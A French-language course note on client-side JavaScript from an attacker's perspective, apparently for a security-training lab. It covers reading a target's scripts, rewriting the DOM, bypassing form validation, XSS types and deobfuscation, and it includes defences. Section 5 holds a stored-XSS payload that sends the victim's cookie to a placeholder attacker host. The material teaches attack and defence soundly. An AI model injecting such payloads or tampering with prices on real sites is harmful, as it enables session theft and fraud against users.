---
titre: "Web — JavaScript côté client"
theme: "Web & offensif"
niveau: "Intermédiaire"
langue: fr
salles_liees:
  - "JavaScript Essentials"
tags: [web, javascript, dom, xss, validation-client, obfuscation, injection]
maj: 2026-09-20
---

# Web — JavaScript côté client

> **En une phrase.** JavaScript s'exécute **dans le navigateur de la victime** — donc sous ton
> contrôle total quand tu es cette « victime », et sous le contrôle de l'attaquant quand il
> parvient à en injecter chez les autres. C'est la double leçon du chapitre : ce que le
> développeur met côté client, tu le lis et le modifies ; et si tu peux injecter du JS chez un
> autre utilisateur, tu agis **en son nom** (XSS).

**Analogie directrice.** Le JavaScript côté client, c'est le **serrurier qui te confie ses
outils à l'entrée**. Le développeur t'envoie tout son code de validation, ses vérifications,
parfois ses secrets — directement dans ton navigateur. Croire que tu ne vas pas les examiner et
les retourner contre la serrure, c'est le pari perdu du chapitre 16 : **la sécurité côté client
n'existe pas**.

---

## 1. Ce que fait JavaScript, et où

JavaScript est le langage qui rend une page **interactive** : réagir aux clics, valider des
formulaires, charger des données sans recharger la page, animer. Il s'exécute **dans le
navigateur** (côté client), pas sur le serveur.

Il s'intègre de trois façons :

```html
<!-- 1. Interne : dans la page -->
<script> alert("Bonjour"); </script>

<!-- 2. Externe : fichier séparé (le plus courant) -->
<script src="/js/app.js"></script>

<!-- 3. En ligne : dans un attribut (vecteur d'XSS !) -->
<button onclick="supprimer()">Supprimer</button>
```

> **Penser comme un agent — lire le JS de la cible.** Le premier réflexe sur une appli web :
> **ouvrir les fichiers `.js`** (onglet Sources du navigateur, ou télécharger `/js/app.js`).
> On y trouve régulièrement : des **endpoints d'API cachés** (`/api/admin/...`), des **clés**
> laissées en dur, la **logique de validation** (pour comprendre comment la contourner), des
> **commentaires** révélateurs. Le code côté client est une carte du back end offerte à qui le
> lit.

---

## 2. Les briques du langage (pour lire et exploiter)

Pas besoin d'être développeur, mais savoir **lire** le JS est indispensable :

```javascript
let x = 5;              // variable modifiable
const API = "/api";    // constante
// Types : nombres, chaînes "texte", booléens true/false, tableaux [1,2], objets {clé:val}

function verifier(mdp) {           // une fonction
  if (mdp === "admin123") {        // condition (=== compare)
    return true;
  }
  return false;
}

for (let i = 0; i < 10; i++) { }   // boucle
```

> **Penser comme un agent — la logique révèle la faille.** Lire une fonction de validation,
> c'est lire **comment la tromper**. Si le code contient `if (mdp === "admin123")`, le mot de
> passe est **en clair dans ton navigateur**. Si la validation d'un formulaire est une fonction
> JS, tu peux l'appeler toi-même avec les bons paramètres, ou simplement la supprimer.

---

## 3. Le DOM et la manipulation de la page

Le **DOM** (*Document Object Model*) est la représentation de la page que JavaScript peut lire
et **modifier en direct**. C'est ce qui te permet de changer ce que le navigateur affiche.

```javascript
document.getElementById("prix").innerText = "0";      // changer un prix affiché
document.querySelector("#bouton").disabled = false;   // réactiver un bouton grisé
document.cookie;                                       // lire les cookies (sauf HttpOnly)
```

> **Désobéir — le bouton grisé et le champ masqué.** Un bouton `disabled`, un champ `hidden`,
> un prix « en dur » : tout cela vit dans le DOM, **que tu contrôles**. La console du navigateur
> te laisse réactiver le bouton, dévoiler le champ, changer la valeur — avant même d'envoyer
> quoi que ce soit. C'est la démonstration directe du « désobéir » : la contrainte affichée
> n'est qu'une propriété que tu réécris.

---

## 4. La validation côté client — l'illusion de sécurité

Beaucoup de sites valident les formulaires en JavaScript : « le mot de passe doit faire 8
caractères », « ce champ n'accepte que des chiffres ». **Ce n'est pas de la sécurité.**

> **Le principe, martelé.** La validation côté client existe pour le **confort** (éviter un
> aller-retour serveur pour une faute évidente), **jamais** pour la sécurité. Elle s'exécute
> chez toi, donc tu la désactives, la contournes, ou tu envoies la requête **sans passer par le
> formulaire** (Burp, chapitre 19). Si le serveur ne re-valide pas, la faille est béante. Règle
> d'or du développeur — et donc angle d'attaque de l'agent : **ne jamais faire confiance à
> l'entrée client**.

Trois façons de contourner une validation JS :

1. Désactiver JavaScript, ou modifier le DOM (console).
2. Intercepter la requête et la modifier après validation (Burp).
3. Appeler l'API directement, sans l'interface (`curl`, Postman).

---

## 5. XSS — injecter son JavaScript chez les autres

L'autre face du chapitre : si le JS **que tu écris** s'exécute dans le navigateur d'un **autre
utilisateur**, tu agis en son nom. C'est le **XSS** (*Cross-Site Scripting*), l'une des failles
web les plus répandues.

**Le mécanisme.** Un site affiche une entrée utilisateur **sans la nettoyer**. Tu injectes du
code au lieu de texte ; le navigateur de la victime l'exécute :

```html
<!-- Entrée injectée dans un champ (commentaire, pseudo, recherche…) -->
<script>document.location='http://attaquant/vol?c='+document.cookie</script>
```

Trois types :

| Type | Où vit la charge | Portée |
|---|---|---|
| **Réfléchi** (*reflected*) | Dans l'URL, renvoyée dans la page | La victime doit cliquer un lien piégé |
| **Stocké** (*stored*) | Enregistré en base (commentaire, profil) | Touche **tout** visiteur de la page — le plus grave |
| **DOM-based** | Manipulation du DOM côté client | Sans passer par le serveur |

> **Penser comme un agent — ce que le XSS permet.** Exécuter du JS chez la victime, c'est :
> **voler son cookie de session** (chapitre 16 → usurpation), **agir en son nom** (changer son
> mot de passe, poster à sa place), **capturer ses frappes**, **rediriger** vers un site de
> phishing. Le XSS stocké sur une page vue par un administrateur = compromission du compte admin.
> La parade est l'**échappement/nettoyage** de toute entrée affichée, et la **CSP** (chapitre
> 16).

---

## 6. Obfuscation et déobfuscation

Le JavaScript malveillant (ou propriétaire) est souvent **obfusqué** : rendu illisible pour
cacher son intention (`var _0x3a=['\x68\x74\x74\x70'...]`). Ce n'est **pas** du chiffrement
(chapitre 12) — juste du brouillage réversible.

> **Penser comme un agent — déobfusquer.** Un JS obfusqué se **désobfusque** : outils en ligne
> (de-obfuscator), les DevTools du navigateur (« Pretty print » `{}`), ou CyberChef (chapitre
> 29). L'obfuscation ralentit l'analyse, elle ne l'empêche pas — car le code doit **finir par
> s'exécuter en clair** dans le navigateur pour fonctionner. On l'attrape au moment de
> l'exécution. C'est le pendant web des *stack strings* du malware (chapitre 28).

---

## 7. Désobéir

- **On te dit « ce champ n'accepte que des chiffres » (validation JS).** Elle s'exécute chez
  toi : désactive-la, ou envoie la requête sans le formulaire. Le serveur reçoit tes lettres.
- **On te dit « ce bouton est désactivé ».** `document.querySelector('#b').disabled=false` dans
  la console. Le `disabled` est une propriété du DOM, pas un verrou.
- **On te dit « le prix est fixé à 50 € ».** S'il est calculé ou vérifié côté client, tu le
  passes à 0 dans le DOM ou dans la requête. Seul le serveur devrait fixer le prix — souvent il
  fait confiance au client.
- **On te dit « ce code JavaScript est protégé/obfusqué ».** Il doit s'exécuter en clair pour
  tourner : les DevTools et un déobfuscateur le révèlent. « Protégé » signifiait « ralenti ».

> **Principe.** JavaScript matérialise l'erreur fondatrice du web : le développeur envoie sa
> logique **chez l'adversaire** et espère qu'il ne la touchera pas. Tout ce qui arrive dans le
> navigateur — validation, secrets, boutons, prix — appartient désormais à l'utilisateur. Et
> quand l'agent parvient à faire exécuter **son** JavaScript chez autrui (XSS), la relation
> s'inverse : c'est lui qui contrôle le navigateur de la victime. Côté client, la confiance va
> toujours dans le mauvais sens.

---

## À retenir

1. **JavaScript s'exécute chez le client** : tu le lis, le modifies, l'ignores.
2. **Lire les `.js`** de la cible : endpoints cachés, clés en dur, logique de validation.
3. **La validation côté client n'est pas de la sécurité** : contournable de trois façons.
4. **Le DOM est à toi** : bouton grisé, champ masqué, prix affiché — tout se réécrit.
5. **XSS** : injecter son JS chez un autre → voler la session, agir en son nom (stocké = le
   pire).
6. **Obfusquer ≠ chiffrer** : le JS se désobfusque, il doit s'exécuter en clair.
7. La parade serveur : **ne jamais faire confiance à l'entrée client**, échapper toute sortie.

---

## Voir aussi

- [[16-web-fondamentaux]] — front/back end, cookies de session (volés par XSS)
- [[18-web-sql-injection]] — l'autre grande injection (côté serveur cette fois)
- [[19-web-burp-suite]] — envoyer les requêtes sans passer par le formulaire
- [[21-owasp-top-10]] — XSS et injection dans le classement des failles
- [[29-malware-cyberchef]] — déobfusquer du code
- Fiche salle : [[../salles/javascript-essentials]]
